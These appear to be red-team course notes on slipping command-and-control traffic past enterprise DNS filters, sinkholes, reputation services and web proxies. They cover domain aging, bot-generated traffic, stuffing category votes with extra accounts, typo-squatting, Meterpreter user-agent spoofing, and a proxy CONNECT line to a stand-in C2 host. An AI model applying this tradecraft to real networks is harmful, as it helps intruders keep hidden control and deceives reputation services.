Bypassing Network Filters — Full Module Explanation
1. Overview and Context
 ```
Previous modules:  How to execute code and evade AV/AppLocker
This module:       How to get our C2 traffic OUT through network defenses

Assumption: We already have a foothold inside the network
Goal:       Establish and maintain C2 communication back to our server
Problem:    Enterprise networks have multiple layers of outbound filtering
```
2. The Internet Edge Architecture (Figure 1 / Image 1)

This is the full picture of what enterprise egress traffic passes through:
```
INTERNAL                                                    EXTERNAL
─────────────────────────────────────────────────────────────────────►

[Internal    [Internal   [SSL        [Proxy    [IDS]  [SSL      [Router] [External
 Devices] ──► Firewall]──► Decrypt]──► Server]──────► Encrypt]──────────► Firewall]──► Internet
                               │                  │
                             [DNS]          [Packet Capture]
What each component does

Internal Devices → Our compromised Windows machine, source of all C2 traffic
```
Internal Firewall
```
→ Filters by IP address and PORT NUMBER
→ Uses a blocklist (deny known bad)
→ Example: Block all SMB (port 445) egress
→ Reduces load on downstream devices
→ First line of defense
```
SSL Decrypt
```
→ Man-in-the-middle device for SSL/TLS traffic
→ Decrypts HTTPS → inspects content → re-encrypts
→ The "re-encrypt" device is the SSL Encrypt on the other side
→ This means HTTPS alone does NOT hide our traffic
→ The certificate chain changes — detectable by careful users
```
DNS (branching down from Proxy Server)
```
→ Edge DNS servers perform DOMAIN FILTERING
→ Can deny resolution of disallowed domains
→ Example: Blocks known C2 domains like *.evil.com
→ First checkpoint for name-based traffic
```
Proxy Server
```
→ Inspects HTTP/HTTPS at the APPLICATION LAYER
→ Can filter by URL, content type, user-agent, etc.
→ May also perform IDS functions
→ May perform SSL inspection
→ Deep Packet Inspection (DPI) — analyzes full content
```
IDS (Intrusion Detection System)
```
→ Signature-based detection of known attack patterns
→ Behavioral analysis of traffic patterns
→ Can alert OR block (IPS = Intrusion Prevention System)
→ Snort is a common open-source IDS/IPS
```
Packet Capture
```
→ NOT inline — does NOT block traffic
→ Copies ALL network data for forensic analysis
→ Can alert administrators AFTER the fact
→ Used for incident response investigations
→ Even if we bypass everything else, our traffic may be logged here
```
Router + External Firewall
```
→ Routes allowed traffic to the Internet
→ External firewall handles ingress filtering (inbound attacks)
→ May also filter outbound traffic
```
3. Lab Setup (Figure 2 / Image 2)

The lab simulates a simplified enterprise edge using three machines:
```
[Windows 10] ────► [Ubuntu] ────► Internet ────► [Kali Linux]
  (victim)         (edge defense)                  (attacker)
```
Ubuntu runs:
```
  → dnsmasq    = DNS server with domain filtering
  → Nginx      = Web server (simulates proxy)
  → Snort      = IDS/IPS (packet inspection + custom rules)
```
Access rules:
```
  → Kali can SSH directly to Ubuntu
  → Windows 10 is BEHIND Ubuntu (not directly accessible)
  → Port forwarding: Ubuntu:3389 → Windows 10:3389 (RDP)
  → All Windows traffic goes THROUGH Ubuntu
```
Why domain names instead of IP addresses
Direct IP connections:
```
  → flagged as anomalous by security tools
  → "Who connects directly to 192.168.119.120 without DNS?"
  → Easily blocked by IP blocklists
```
Domain name connections:
```
  → Normal network behavior — matches legitimate traffic
  → C2 server can be MOVED by just updating DNS record
  → Harder to block (need to block the domain, not just IP)
  → "Hides within the noise" of normal web traffic
```
Rule for this module:
  ```
  → ALL reverse shell connections use DOMAIN NAMES
  → Never connect directly to IP addresses
```
4. The Core Problem and Strategy
Our goal:
  Maintain C2 communication from compromised Windows machine
  back to our Kali C2 server

The obstacles (in order):
  1. DNS filtering     → blocks our domain name
  2. IP/Port firewall  → blocks our port/IP
  3. SSL inspection    → decrypts and inspects our HTTPS
  4. Proxy/IDS         → detects our traffic patterns
  5. Packet capture    → logs everything for later analysis

Our strategy:
  "Hide within the noise"
  → Make our traffic look like normal, legitimate web traffic
  → Stay BELOW the detection threshold
  → Never be the loudest or most obvious thing in the logs
5. What This Module Covers
Topics covered later in this module (from the intro):

1. DNS Filtering bypass
   → How DNS-based blocking works
   → How to evade domain filtering

2. IP/Port Filtering bypass
   → How firewall rules work
   → Techniques to avoid port blocking

3. SSL Inspection bypass
   → How SSL decryption works
   → How to detect and handle it

4. Proxy/IDS bypass
   → How deep packet inspection works
   → How to make traffic look legitimate

5. Domain Fronting
   → Using CDN infrastructure to hide C2 domains
   → Traffic appears to go to legitimate services (AWS, Azure)

6. DNS Tunneling
   → Encoding C2 data inside DNS queries/responses
   → Bypasses all HTTP/HTTPS filtering
   → Works even when only DNS traffic is allowed
6. Key Concepts Summary
Defense taxonomy for this module
Defense	What it filters	How it filters
DNS filtering	Domain names	Blocklist/allowlist of domains
Internal firewall	IP + port	Packet header inspection
SSL inspection	HTTPS content	Decrypt → inspect → re-encrypt
Proxy server	HTTP/HTTPS content	DPI, URL categories, user-agent
IDS/IPS	Traffic patterns	Signatures + behavioral analysis
Packet capture	Everything	Logs all traffic for forensics
External firewall	IP + port	Standard firewall rules
The attacker's mental model
For each defense layer, ask:
  1. What does it inspect?       (headers? content? domains?)
  2. What does it block?         (IPs? ports? keywords? patterns?)
  3. What does "normal" look like to it?
  4. How can we make our traffic look "normal"?

Key insight: These systems rely on THRESHOLDS and SIGNATURES
  → Unusual traffic patterns trigger alerts
  → Known-bad signatures trigger alerts
  → "Normal" traffic passes through

Goal: Be normal. Be expected. Be boring.
7. Why This Module Matters
Previous modules achieved:
  ✅ Code execution on the target
  ✅ AV evasion
  ✅ AppLocker bypass
  ✅ AMSI bypass

But if the C2 connection is blocked:
  ❌ No reverse shell reaches us
  ❌ No Meterpreter session
  ❌ No post-exploitation
  ❌ All previous work is wasted

Network filter bypass is the final bridge
between code execution and actual control.

The module continues with detailed implementations of bypasses for each layer, using tools like:

Snort for IDS rule analysis and evasion
Nginx for proxy behavior understanding
dnsmasq for DNS filtering analysis
Domain fronting via CDN providers
DNS tunneling via custom DNS implementations

Each subsequent section builds on this foundational architecture to demonstrate specific bypass techniques against each defensive layer.

## DNS Filters — Full Explanation

---

## 1. What DNS Filters Are

```
DNS Filter = First checkpoint for outbound traffic

Normal DNS flow:
  Client asks "what is the IP of evil-c2.com?"
      ↓
  DNS server looks it up
      ↓
  Returns the IP address
      ↓
  Client connects to that IP

Filtered DNS flow:
  Client asks "what is the IP of evil-c2.com?"
      ↓
  DNS filter checks against blocklist
      ↓
  Domain found on blocklist → TWO possible responses:
    1. DROP the request (return nothing)
    2. Return a SINKHOLE IP (redirect to block page or monitoring)
```

---

## 2. How DNS Filtering Works

### Blocklist-based filtering
```
Most DNS filters compare requested domains against:
  → Known malicious domain lists (e.g. malwaredomainlist.com)
  → Internal enterprise blocklists
  → Domain reputation services (IPVoid, VirusTotal)
  → Domain categorization databases

Advanced systems also use:
  → Heuristics (is this domain suspicious by pattern?)
  → Domain age (newly registered domains = suspicious)
  → DNS query frequency analysis
```

### Domain categorization
```
Modern DNS filters don't just block "malicious" domains
They block entire CATEGORIES of sites:

Examples of blocked categories in enterprises:
  → Social media (Facebook, Twitter)
  → Streaming (Netflix, YouTube)
  → Gambling
  → Adult content
  → Webmail (Gmail, Yahoo Mail)
  → Newly registered domains

For attackers:
  → Our C2 domain must NOT fall into any blocked category
  → Being categorized as "News" or "Business" is ideal
  → Being uncategorized is often treated as suspicious
```

### Sinkholes
```
A sinkhole IP is returned INSTEAD of the real IP when blocked.
The sinkhole can:
  → Show a block page (user sees "This site is blocked")
  → Silently log the connection (analyst reviews later)
  → Forward traffic to a monitoring device
  → Simply drop the connection

Key insight: A sinkhole doesn't just block — it can MONITOR
→ Even failed DNS lookups can reveal attacker infrastructure
→ Defenders can see WHAT domains we tried to reach
```

---

## 3. Live Demo: OpenDNS Sinkhole

### Setting DNS to Google (no filtering)
```bash
# Change nameserver to Google's DNS
sudo bash -c "echo nameserver 8.8.8.8 > /etc/resolv.conf"

# Lookup the OpenDNS test domain
nslookup www.internetbadguys.com

# Output:
Server:  8.8.8.8
Address: 8.8.8.8#53

Non-authoritative answer:
Name:    www.internetbadguys.com
Address: 67.215.92.210   ← Real IP returned, no filtering
```

**Image 1 (Figure 3)** shows the result of browsing to `www.internetbadguys.com` through Google's DNS:
```
Page says: "InternetBadGuys.com is only a demonstration site.
            If you were using OpenDNS, real phishing sites would be blocked."

→ Google's DNS does NOT filter this domain
→ The real site loads normally
→ If this were a real phishing site, the user would see the real content
```

### Switching to OpenDNS (filtering active)
```bash
# Change nameserver to OpenDNS
sudo bash -c "echo nameserver 208.67.222.222 > /etc/resolv.conf"

# Lookup the same domain
nslookup www.internetbadguys.com

# Output:
Server:  208.67.222.222
Address: 208.67.222.222#53

Non-authoritative answer:
Name:    www.internetbadguys.com
Address: 146.112.61.108      ← SINKHOLE IP! Different from real IP
Address: ::ffff:146.112.61.108
```

**Image 2 (Figure 4)** shows what the user sees when OpenDNS sinkholes the domain:
```
Cisco Umbrella block page:
  ⚠ "This site is blocked due to a phishing threat."
  Domain: www.internetbadguys.com
  "Sorry, www.internetbadguys.com has been blocked by your network administrator."
  Options: "Report an incorrect block" | "Diagnostic Info"

→ The user is redirected to Cisco Umbrella's servers (146.112.61.108)
→ OpenDNS was acquired by Cisco and rebranded as "Cisco Umbrella"
→ The real site never receives the request
→ The sinkhole IP hosts this warning page
```

### What happened at the DNS level
```
Google DNS:   www.internetbadguys.com → 67.215.92.210  (real server)
OpenDNS:      www.internetbadguys.com → 146.112.61.108 (Cisco sinkhole)

The difference in returned IP reveals whether filtering is active.
As an attacker:
  → Our domain resolving to a different IP = we've been blocked
  → We need a domain that ALL DNS providers return correctly
```

---

## 4. Domain Reputation Services (IPVoid)

**Image 3 (Figure 5)** shows the IPVoid results for `textspeier.de`:

```
IPVoid aggregates results from 16+ different DNS filtering providers:

#   DNS Service                    Status
─────────────────────────────────────────────
1)  AdGuard DNS (Default)          ⊘ Blocked
2)  AdGuard DNS (Family)           ⊘ Blocked
3)  CleanBrowsing                  ⊘ Blocked
4)  Comodo Secure DNS              ✓ Clean
5)  Neustar Recursive DNS (Biz)    ✓ Clean
6)  Neustar Recursive DNS (Family) ✓ Clean
7)  Neustar Recursive DNS (Threat) ✓ Clean
8)  Norton ConnectSafe (A)         ✓ Clean
9)  Norton ConnectSafe (B)         ✓ Clean
10) Norton ConnectSafe (C)         ✓ Clean
11) Quad9                          ⊘ Blocked
12) SafeDNS                        ⊘ Blocked
13) SafeSurfer                     ✓ Clean
14) Strongarm                      ✓ Clean
15) Yandex.DNS (Family)            ✓ Clean
16) Yandex.DNS (Safe)              ✓ Clean
```

### Reading the results for attackers
```
5 out of 16 services block textspeier.de:
  → AdGuard (Default + Family)
  → CleanBrowsing
  → Quad9
  → SafeDNS

What this means for a C2 domain:
  → If a target enterprise uses any of these 5 services → BLOCKED
  → If they use the other 11 → ALLOWED

Key insight:
  → You need to check YOUR C2 domain before an engagement
  → Being blocked by even ONE provider could ruin the op
  → Different enterprises use different DNS providers
  → Ideally: 0 blocks across ALL providers
```

### How enterprises use aggregated reputation
```
DNS reputation aggregation workflow:

1. Client requests domain resolution
2. Enterprise DNS queries MULTIPLE reputation providers
3. Each provider returns: SAFE or MALICIOUS
4. A WEIGHTED DECISION is made:
   → If 3+ providers say malicious → BLOCK
   → If 1 provider says malicious → ALERT only
   → If 0 providers flag it → ALLOW
5. The weighted threshold varies per organization
```

---

## 5. Domain Categorization (OpenDNS Checker)

**Figure 6** (described in text) shows that `cnn.com` is categorized as "News/Media":

```
OpenDNS domain categorization for cnn.com:
  Category: News/Media

Why categorization matters for attackers:

GOOD categories (likely allowed in enterprises):
  → News/Media        (like cnn.com)
  → Business/Economy
  → Technology
  → Software/Technology

BAD categories (likely blocked):
  → Newly Registered Domains  ← most C2 domains fall here
  → Uncategorized             ← also suspicious
  → Phishing                  ← immediate block
  → Malware                   ← immediate block
  → Hacking                   ← immediate block
  → Webmail                   ← often blocked in enterprises
  → Social Networks           ← often blocked
```

---

## 6. The WannaCry Sinkhole Story (Real-World Example)

```
May 2017: WannaCry ransomware infects ~200,000 machines in 150 countries

How the developer coded a "kill switch":
  1. Before encrypting files, the malware resolved a specific domain:
     iuqerfsodp9ifjaposdfjhgosurijfaewrwergwea.com
  2. If the domain RESOLVED (had a live web server responding):
     → Malware TERMINATED itself
  3. If the domain did NOT resolve:
     → Malware CONTINUED encrypting

The developer's intent:
  → Domain was NOT registered → no response → malware runs freely
  → If in an analysis sandbox with internet filtering → domain wouldn't resolve
     → malware would think it was in an isolated environment and stop
     (sandboxes often route all DNS to a sinkhole)

What actually happened:
  → Security researcher Marcus Hutchins noticed the unregistered domain
  → He REGISTERED the domain for a few dollars
  → He set up a web server to respond to HTTP requests
  → Suddenly: ALL WannaCry infections worldwide tried to resolve the domain
  → Domain resolved → malware STOPPED on every infected machine

The sinkhole stopped the entire outbreak instantly.
This is a perfect example of how DNS control = malware control.
```

---

## 7. Implications for Attackers: What to Check Before an Engagement

```
Before registering a C2 domain, check:

1. Domain reputation (IPVoid.com):
   → Must be CLEAN across all major providers
   → Especially: Quad9, AdGuard, CleanBrowsing

2. Domain categorization (OpenDNS checker):
   → Must be categorized as benign
   → "News", "Business", "Technology" = good
   → Uncategorized = suspicious (new domain)

3. Domain age:
   → Old domains are more trusted
   → Newly registered domains are automatically suspicious
   → Buy aged domains when possible (domain fronting helps here)

4. Historical reputation:
   → Check if the domain was EVER used for malicious purposes
   → VirusTotal, URLVoid, Shodan historical data

5. DNS provider testing:
   → Manually test with nslookup against multiple providers
   → Different enterprises use different DNS providers
   → Test with: 8.8.8.8 (Google), 208.67.222.222 (OpenDNS),
                9.9.9.9 (Quad9), 1.1.1.1 (Cloudflare)
```

---

## 8. Summary: DNS Filtering Layers

```
┌─────────────────────────────────────────────────────────────┐
│  DNS FILTERING MECHANISMS                                   │
├──────────────────────┬──────────────────────────────────────┤
│  Blocklist           │ Known malicious domains → blocked    │
│  Sinkhole            │ Returns fake IP → block page or log  │
│  Categorization      │ Category-based blocking              │
│  Reputation scoring  │ Multi-provider weighted decision      │
│  Heuristics          │ Suspicious patterns → flagged        │
└──────────────────────┴──────────────────────────────────────┘

┌─────────────────────────────────────────────────────────────┐
│  ATTACKER REQUIREMENTS FOR A CLEAN C2 DOMAIN               │
├─────────────────────────────────────────────────────────────┤
│  ✅ Not on any blocklist (IPVoid = all green)               │
│  ✅ Benign categorization (News, Business, Tech)            │
│  ✅ Aged domain (not newly registered)                      │
│  ✅ No historical malicious usage                           │
│  ✅ Resolves correctly from multiple DNS providers          │
│  ✅ Not on VirusTotal/URLVoid detection lists               │
└─────────────────────────────────────────────────────────────┘
```

The module continues with **bypass techniques** for DNS filtering, followed by bypasses for IP/port filtering, SSL inspection, proxy servers, and finally the more advanced techniques of **domain fronting** and **DNS tunneling**.



## Dealing with DNS Filters — Full Explanation

---

## 1. The Core Challenge

```
Problem: Our C2 domain gets blocked by DNS filtering
Goal:    Select a domain that is:
           1. Appears LEGITIMATE
           2. Allowed by the target's POLICY
           3. NOT on any blocklist

This requires preparation WELL IN ADVANCE of an engagement.
DNS reputation is built over time — you can't rush it.
```

---

## 2. The "Newly Seen Domain" Problem

```
Registering a brand new domain is the WORST thing you can do:

New domain characteristics:
  → Less than 1 week old
  → Zero historical traffic
  → No previous DNS lookups
  → No web content
  → No reputation history

How DNS filters treat new domains:
  → Automatically flagged as "Newly Seen Domain" category
  → Treated with HIGH suspicion
  → Often blocked by default in enterprise environments

Why: Both malware authors AND penetration testers
     constantly register new domains → pattern detected → blocked

Solution:
  → Register domains WEEKS OR MONTHS before an engagement
  → Generate REAL traffic to the domain in advance
  → Build a legitimate reputation over time
  → Have MULTIPLE domains prepared to swap if one gets blocked
```

---

## 3. Domain Category Management

### Why category matters
```
DNS filters don't just block "malicious" domains
They block entire CATEGORIES based on corporate policy

Common enterprise-blocked categories:
  → Webmail (Gmail, Yahoo, Outlook)      ← HIGH risk of malware
  → Social networks
  → Gambling / Adult content
  → Newly registered domains
  → Uncategorized domains               ← treated as suspicious

Safe categories for C2:
  → News/Media
  → Business/Economy
  → Technology/Software
  → Shopping (less common block)
  → Food/Cooking                        ← very safe choice
```

### Pre-populating your domain with content
```
Steps to get a benign category:

1. Register the domain well in advance
2. Host a REALISTIC-LOOKING legitimate website on it
   Example: A cooking blog with real recipes
            A tech news site with real articles
            A small business website

3. Generate traffic to it:
   → Set up social media profiles linking to it
   → Submit it to search engines
   → Have bots visit it regularly

4. Submit for categorization YOURSELF
   → OpenDNS allows you to VOTE on category
   → You can suggest your own category
   → Community members can vote

5. If already flagged as malicious:
   → Take the domain down
   → Host completely legitimate content
   → Request RE-CATEGORIZATION
   → This actually works because providers
     want to avoid false positives
```

### OpenDNS voting system (Figures 7 and 8)

**Figure 7** shows the OpenDNS vote interface for `parcelsapp.com`:
```
OpenDNS domain tagging allows users to VOTE on a domain's category.
You can vote on:
  → Other users' suggestions
  → Submit your own category suggestion

This means as an attacker you can:
  → Register your C2 domain
  → Host legitimate content
  → Vote it into a "safe" category like "News" or "Business"
  → Have other accounts vote to reinforce your submission
```

**Figure 8** shows the category submission form:
```
"Submit category for parcelsapp.com"

If voting alone is insufficient:
  → Submit the domain for a full COMMUNITY REVIEW
  → Suggest a specific category
  → The community votes and the category gets updated

Practical use:
  → Even if a domain gets incorrectly flagged as malicious
  → You can dispute it and request a different category
  → As long as your content looks clean, re-categorization succeeds
```

---

## 4. Making the Domain NAME Look Legitimate

### Natural Language Processing (NLP) filtering
```
Advanced DNS filters now use NLP to analyze domain names:
  → Does the domain "read" like a real word or phrase?
  → Does it contain random characters?
  → Does it look machine-generated?

Examples that FAIL NLP analysis:
  → x7k3m2p9.com          ← random characters
  → 192-168-1-1-proxy.com ← IP-based, suspicious pattern
  → asdfjkl.com           ← random keyboard mashing

Examples that PASS NLP analysis:
  → secureupdates.com     ← reads naturally
  → cloudservicehub.com   ← legitimate sounding
  → newsfeeddaily.com     ← sounds like a real site
```

### Typo-squatting technique
```
Definition: Registering domains that look like legitimate ones
            with subtle character changes

If target uses: example.com

Typo-squatted versions:
  examp1e.com    ← number 1 instead of letter l (visually identical)
  examlpe.com    ← transposed letters
  exomple.com    ← one letter changed
  examplle.com   ← doubled letter

Why it works:
  → Visually similar to trusted domains
  → Users may click phishing links without noticing
  → DNS filters may allow it (looks similar to a trusted domain)

Warning:
  → Some advanced services specifically DETECT typo-squatting
  → They compare your domain against known popular domains
  → If detected → flagged and potentially blocked
  → Use sparingly and check detection before engagement
```

---

## 5. Checking Your C2 IP Address Reputation

```
The domain is not the only thing that matters
The IP ADDRESS of your C2 server matters too

Shared hosting problem:
┌────────────────────────────────────────┐
│  Shared hosting server: 192.168.1.100  │
│    Site A: legitimate business         │
│    Site B: YOUR C2 server              │
│    Site C: was used for phishing ←     │
│    Site D: had a browser exploit ←     │
└────────────────────────────────────────┘

If Site C or D was flagged:
  → The IP 192.168.1.100 gets flagged as MALICIOUS
  → ALL sites on that IP get the same reputation
  → YOUR C2 server gets blocked even though it's "clean"
  → Your domain resolves fine but the CONNECTION is blocked
```

### IP reputation checklist before engagement
```
Check your C2 IP against:

1. VirusTotal (virustotal.com)
   → Aggregates reports from 70+ security vendors
   → Shows historical malicious activity from that IP

2. IPVoid (ipvoid.com)
   → Checks against multiple DNS and IP reputation services
   → Similar to what enterprises use for filtering

3. Shodan (shodan.io)
   → Shows what services are exposed
   → Shows historical data about the IP

4. AbuseIPDB (abuseipdb.com)
   → Community-reported IP abuse database

If the IP is flagged:
  → Get a DIFFERENT server (different IP range)
  → Use a dedicated IP, not shared hosting
  → Consider using a CDN to mask your real IP
```

---

## 6. Complete Pre-Engagement DNS Checklist

```
Timeline: Start MONTHS before the engagement

WEEKS/MONTHS BEFORE:
  ✅ Register domain with legitimate-sounding name
  ✅ Check domain against IPVoid (all providers clean)
  ✅ Check domain against VirusTotal
  ✅ Host realistic-looking legitimate website content
  ✅ Submit to search engines (Google, Bing)
  ✅ Generate organic-looking traffic
  ✅ Submit to OpenDNS for category classification
  ✅ Vote for a benign category on OpenDNS
  ✅ Verify categorization across providers

DAYS BEFORE:
  ✅ Re-check domain reputation (may have changed)
  ✅ Check C2 server IP against VirusTotal and IPVoid
  ✅ Use dedicated IP (avoid shared hosting)
  ✅ Prepare 2-3 BACKUP domains (ready to swap)
  ✅ Test DNS resolution from multiple providers:
     nslookup yourdomain.com 8.8.8.8      (Google)
     nslookup yourdomain.com 208.67.222.222 (OpenDNS)
     nslookup yourdomain.com 9.9.9.9       (Quad9)
     nslookup yourdomain.com 1.1.1.1       (Cloudflare)

DURING ENGAGEMENT:
  ✅ Monitor domain reputation continuously
  ✅ Have backup domains ready to activate immediately
  ✅ If domain gets blocked → swap to backup domain
  ✅ Never reuse a burned domain
```

---

## 7. Summary: DNS Filter Bypass Strategy

| Threat | Defense | Bypass |
|---|---|---|
| Newly registered domain | "Newly Seen" automatic block | Register months in advance, generate traffic |
| Blocked category | Corporate policy blocks category | Host benign content, submit for re-categorization |
| NLP pattern detection | Random-looking domains flagged | Use natural-sounding domain names |
| Typo detection | Typo-squatted domains flagged | Check against typo detection services first |
| IP reputation | Shared hosting IP flagged | Dedicated IP, check IPVoid/VirusTotal beforehand |
| Domain blocklist | Known bad domain blocked | Have multiple backup domains prepared |

```
Key mindset: DNS reputation is built like TRUST
  → It takes time to build
  → It can be destroyed instantly
  → You must maintain it actively
  → Always have backup options ready

"The best C2 domain is one that looks like
 it's been around for years and belongs to
 a boring, harmless website nobody cares about."
```




## Web Proxies — Full Explanation

---

## 1. What a Web Proxy Is

```
A web proxy server sits between internal clients and the internet.
It TERMINATES the client's connection and creates a NEW one externally.

Client never talks directly to the internet.
The proxy talks to the internet ON BEHALF of the client.

Key capabilities:
  → URL and IP filtering
  → HTTPS inspection (Man-in-the-Middle)
  → Header reading, insertion, deletion, modification
  → Content blocking and category filtering
  → Full request/response logging
```

---

## 2. How a Proxy Works (Image 2 / Figure 9)

The diagram shows the complete proxy flow with actual IP addresses and packet contents:

### Outbound flow (request going OUT)

```
INTERNAL SIDE:                        EXTERNAL SIDE:
─────────────────────────────────────────────────────

Workstation                           Web proxy → Internet → www.example.com
ip: 10.0.0.1                         internal: 10.0.0.254
                                      external: 12.0.0.1

Packet 1 (client → proxy):           Packet 2 (proxy → server):
  ip.src = 10.0.0.1                    ip.src = 12.0.0.1    ← NAT! Real IP hidden
  ip.dst = 10.0.0.254 ← proxy IP       ip.dst = 93.184.216.34 ← real server IP
  GET /index.html                       GET /index.html
  Host: www.example.com                 Host: www.example.com
```

### Inbound flow (response coming BACK)

```
EXTERNAL SIDE:                        INTERNAL SIDE:
─────────────────────────────────────────────────────

www.example.com → Internet → Proxy    Proxy → Workstation

Packet 3 (server → proxy):           Packet 4 (proxy → client):
  ip.src = 93.184.216.34               ip.src = 10.0.0.254
  ip.dst = 12.0.0.1                    ip.dst = 10.0.0.1
  Contents of index.html               Contents of index.html
```

### What this means for attackers
```
The web server (our C2) NEVER sees:
  → The real internal IP (10.0.0.1) of our compromised machine
  → Any direct connection from the victim

The proxy CAN see:
  → Every URL we request
  → Every HTTP header (User-Agent, Host, Referer, etc.)
  → The full request method and path
  → The full response content (if HTTPS inspection enabled)
  → Timestamps of every request

Everything is LOGGED and potentially reviewed by SIEM systems.
```

---

## 3. What the Proxy Inspects and Logs

```
Every HTTP/HTTPS request generates a log entry containing:

  ┌────────────────────────────────────────────────────────┐
  │  Timestamp:   2024-01-15 14:23:11                      │
  │  Client IP:   10.0.0.1                                 │
  │  Method:      GET                                      │
  │  Host:        www.example.com                          │
  │  URL:         /index.html                              │
  │  User-Agent:  Mozilla/5.0 (Windows NT 10.0...)         │
  │  Referer:     https://google.com                       │
  │  Status:      200                                      │
  │  Bytes:       4521                                     │
  └────────────────────────────────────────────────────────┘

If SIEM is deployed:
  → Logs are forwarded to central log server
  → Automated rules analyze patterns
  → Unusual patterns generate ALERTS
  → Security analysts review suspicious logs

Anomalies that trigger alerts:
  → Unknown User-Agent strings
  → Connections to uncategorized domains
  → Unusual request timing patterns (C2 beaconing)
  → Connections to newly registered domains
  → HTTP requests that don't follow standards
  → User-Agent doesn't match expected OS/browser
```

---

## 4. Making Our Payload Proxy-Aware

### The problem
```
Default payload behavior WITHOUT proxy awareness:

Compromised machine tries to connect:
  → Opens TCP connection directly to C2_IP:443
  → The proxy INTERCEPTS this
  → The proxy sees a non-HTTP connection
  → Proxy BLOCKS it (doesn't match any HTTP rule)

Result: Connection fails even if the domain/IP is allowed.
```

### The solution
```
Proxy-aware payload behavior:

1. Payload detects local proxy settings
   (Windows stores proxy settings in the registry/IE settings)

2. Payload uses the proxy instead of direct connection:
   → Sends CONNECT request to proxy:
     "CONNECT c2server.com:443 HTTP/1.1"
   → Proxy establishes the tunnel
   → C2 traffic flows through the proxy tunnel

Meterpreter HTTP/S payload:
  → Uses InternetSetOptionA Win32 API
  → Automatically reads and applies Windows proxy settings
  → Behaves like a legitimate browser requesting resources
  → This is WHY Meterpreter's HTTP/S payload is preferred
```

---

## 5. Domain and URL Categorization Check

### Symantec Bluecoat (Figure 10)
```
Before an engagement, check your C2 domain against
multiple categorization services:

Example check for makehamburgers.com:
  → Status: UNCATEGORIZED

Problem: Uncategorized domains are often blocked
         or flagged as suspicious by enterprise proxies

Solution options:
  1. Submit the domain for categorization
  2. Use a cloud/CDN domain that's already trusted
  3. Host content that earns a benign category
```

### Using cloud/CDN domains (auto-whitelisted)
```
Instead of registering your own domain,
host your C2 behind trusted infrastructure:

Auto-trusted domains (usually allowed by default):
  → cloudfront.net    (Amazon CloudFront CDN)
  → azurewebsites.net (Microsoft Azure)
  → wordpress.com     (WordPress hosting)
  → github.io         (GitHub Pages)
  → appspot.com       (Google App Engine)

Why they work:
  → These domains host LEGITIMATE business websites
  → Enterprises can't block them without breaking business
  → They already have excellent reputation scores
  → This concept leads to "Domain Fronting" (covered later)
```

---

## 6. The User-Agent Problem (Image 1 / Figure 11)

### What a User-Agent is
```
Every HTTP request includes a User-Agent header that identifies:
  → The browser name and version
  → The operating system and version
  → The rendering engine

Example User-Agent for Microsoft Edge:
Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 
(KHTML, like Gecko) Chrome/70.0.3538.102 Safari/537.36 Edge/18.19582
```

### Breaking down the User-Agent (Image 1 / Figure 11)

The useragentstring.com tool analyzed this Edge string:

```
Component           | Meaning
────────────────────┼──────────────────────────────────────────
Mozilla/5.0         | Mozilla compatibility token (historical, all browsers use it)
Windows NT 10.0     | Operating System: Windows 10
Win64               | 64-bit Windows (AMD64/IA64)
x64                 | 64-bit architecture
AppleWebKit/537.36  | Browser engine: WebKit (Apple's web engine)
KHTML, like Gecko   | WebKit compatibility with KHTML/Gecko
Chrome/70.0.3538.102| Chrome version 70 (Edge is Chromium-based)
Safari/537.36       | Safari compatibility token
Edge/18.19582       | Actual browser: Microsoft Edge version 18.19582
```

### Why User-Agent matters for proxy bypass
```
Proxy server can filter by User-Agent:

Scenario: Enterprise uses Windows 10 + Microsoft Edge

Allowed:  Mozilla/5.0 (Windows NT 10.0...) Edge/18.19582
Blocked:  Mozilla/5.0 (Macintosh; Intel Mac OS X...) Chrome/...
          ↑ macOS detected on a Windows-only network = suspicious

Blocked:  python-requests/2.25.1
          ↑ Script/tool detected = definitely blocked

Blocked:  Go-http-client/1.1
          ↑ Golang HTTP client = C2 framework detected

Default Meterpreter User-Agent:
  "Mozilla/4.0 (compatible; MSIE 6.0; Windows NT 5.1)"
  ↑ This is Internet Explorer 6 on Windows XP
  ↑ IMMEDIATELY suspicious in a modern Windows 10 environment
  ↑ Will likely be blocked or trigger alerts
```

### Setting the correct User-Agent in Meterpreter
```
# In Metasploit, set the custom User-Agent:
msf5> set HttpUserAgent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.102 Safari/537.36 Edge/18.19582"

# This makes our Meterpreter traffic look exactly
# like a legitimate Edge browser on Windows 10
```

### How to find the correct User-Agent to use
```
Method 1: Social engineering
  → Ask a pretext question to identify what browser they use
  → "What browser does your IT department standardize on?"

Method 2: Packet capture from inside
  → If you have initial access, sniff HTTP traffic
  → Capture a real browser's requests from the network
  → Copy the exact User-Agent string seen in the capture

Method 3: Use useragentstring.com
  → Browse the database of real User-Agent strings
  → Select the one that matches the target's likely browser
  → Verify it matches the OS version too

Key rule: User-Agent MUST match the expected:
  → Browser (Edge, Chrome, Firefox)
  → OS (Windows 10, not macOS if target is Windows-only)
  → Version (not an outdated version if org keeps up-to-date)
```

---

## 7. HTTP Protocol Compliance

```
Proxies check if traffic LOOKS like real HTTP:

Required for legitimate-looking C2 traffic:
  ✅ Proper HTTP method (GET, POST)
  ✅ Valid HTTP version (HTTP/1.1 or HTTP/2)
  ✅ Required headers (Host, User-Agent, Accept)
  ✅ Proper response handling
  ✅ Realistic request timing (not constant high-speed beaconing)
  ✅ Realistic request patterns (not always same URL)

Meterpreter uses HttpOpenRequestA Win32 API:
  → Creates proper HTTP requests
  → Includes all required headers
  → Follows HTTP standards
  → Looks like real browser traffic
```

---

## 8. Web Proxy Bypass Checklist

```
Before engagement:
  ✅ Verify payload is proxy-aware (Meterpreter HTTP/S = yes)
  ✅ Check C2 domain categorization (Symantec Bluecoat, OpenDNS)
  ✅ Categorize domain as benign if uncategorized
  ✅ Consider using CDN/cloud domains (cloudfront.net, etc.)
  ✅ Determine target's browser and OS (social eng or recon)
  ✅ Set correct User-Agent matching expected browser
  ✅ Verify User-Agent is not flagged as a tool/script
  ✅ Ensure C2 traffic follows proper HTTP standards
  ✅ Configure realistic beaconing intervals (not too frequent)

During engagement:
  ✅ Monitor for blocked connections
  ✅ Check proxy logs if accessible
  ✅ Rotate User-Agents if one gets blocked
  ✅ Have backup C2 domains ready
```

---

## 9. Summary: Proxy vs DNS Filter Comparison

| Aspect | DNS Filter | Web Proxy |
|---|---|---|
| What it inspects | Domain names only | Full URLs, headers, content |
